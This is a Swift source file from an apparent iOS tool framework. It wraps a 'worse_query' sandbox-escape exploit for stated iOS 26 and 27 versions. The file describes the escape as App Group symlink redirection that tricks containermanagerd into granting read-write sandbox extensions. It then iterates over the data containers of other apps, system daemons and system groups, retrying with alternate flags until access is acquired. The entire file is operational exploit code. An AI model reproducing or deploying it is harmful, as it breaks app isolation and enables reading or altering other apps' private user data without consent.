import Foundation

struct WorseQueryMethod: AccessMethod {
    let id = "worse_query"
    let name = "worse_query"
    let credit = "forcequitOS + 0xjohnny"
    let sourceURL = "https://github.com/forcequitOS/worse_query"

    let supportedVersions: [ClosedRange<IOSVersion>] = [
        IOSVersion(26, 0, 0)...IOSVersion(26, 7, 2),
        IOSVersion(27, 0, 0)...IOSVersion(27, 2, 0)
    ]

    let requiredEntitlements = ["com.apple.security.application-groups"]

    let mechanism =
        "App Group symlink redirection → containermanagerd issues a " +
        "read-write sandbox extension for the target path, consumed via " +
        "sandbox_extension_consume()."

    let accessLevel: AccessLevel = .appContainers

    private static let containerPaths: [String] = [
        "/var/mobile/Containers/Data/Application",
        "/var/mobile/Containers/Shared/AppGroup",
        "/var/mobile/Containers/Data/InternalDaemon",
        "/var/mobile/Containers/Data/PluginKitPlugin",
        "/var/containers/Data/System",
        "/var/containers/Shared/SystemGroup"
    ]

    func activate() throws -> FileHandle {
        let version = IOSVersion.current()
        guard supports(version) else {
            throw AccessError.unsupportedVersion(version)
        }

        guard let group = SigningIdentity.resolveAppGroup() else {
            throw AccessError.activationFailed("no app group in profile")
        }

        let altFlags = version.major == 26

        var lastError: Int64 = 0
        var acquired = 0
        for path in Self.containerPaths {
            let handle = worse_query(path, group, altFlags, true)
            if handle >= 0 {
                acquired += 1
            } else if handle != -255 {
                lastError = handle
                if handle == -1 || handle == -2 { break }
            }
        }

        if acquired > 0 { return PosixFileHandle() }

        if lastError == 0 && acquired == 0 {
            let flipped = !altFlags
            for path in Self.containerPaths {
                let handle = worse_query(path, group, flipped, true)
                if handle >= 0 {
                    acquired += 1
                } else if handle != -255 {
                    lastError = handle
                    if handle == -1 || handle == -2 { break }
                }
            }
            if acquired > 0 { return PosixFileHandle() }
        }

        let detail: String
        switch lastError {
        case -1:   detail = "app group unavailable"
        case -2:   detail = "failed to resolve containermanager functions"
        case -3:   detail = "failed to create query"
        case -4:   detail = "failed to create symlink"
        case -5:   detail = "query rejected by containermanagerd"
        case -6:   detail = "no sandbox token (iOS \(version), group: \(group))"
        case -255: detail = "target path doesn't exist"
        default:   detail = "error \(lastError)"
        }
        throw AccessError.activationFailed(detail)
    }
}
